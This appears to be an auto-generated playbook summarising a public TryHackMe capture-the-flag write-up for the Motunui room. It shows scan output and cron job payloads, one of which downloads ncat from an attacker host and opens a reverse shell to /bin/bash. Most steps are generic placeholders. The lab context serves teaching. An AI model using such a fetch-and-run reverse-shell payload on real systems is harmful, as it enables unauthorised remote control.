# Motunui

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-31D1381CAC263893`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/motunui.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/motunui.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Public tryhackme write-up for Motunui.

## Concept

Reproduce the documented solution for Motunui and recover the flag.

## Objective

Reproduce the documented solution for Motunui and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

gobuster, ffuf, wget, file, wireshark

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** 22/tcp   open  ssh         syn-ack OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http        syn-ack Apache httpd 2.4.29 ((Ubuntu))
139/tcp  open  netbios-ssn syn-ack Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn syn-ack Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
3000/tcp open  ppp?        syn-ack
5000/tcp open  ssl/http    syn-ack Node.js (Express middleware)

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
{
  "job":"* * * * * echo \"They have stolen the heart from inside you, but that does not define you\" > /tmp/quote"
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
{
  "job":"* * * * * wget http://attack-box/ncat && chmod +x ncat && ./ncat -e /bin/bash attack-box"
}

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/motunui.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/motunui.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
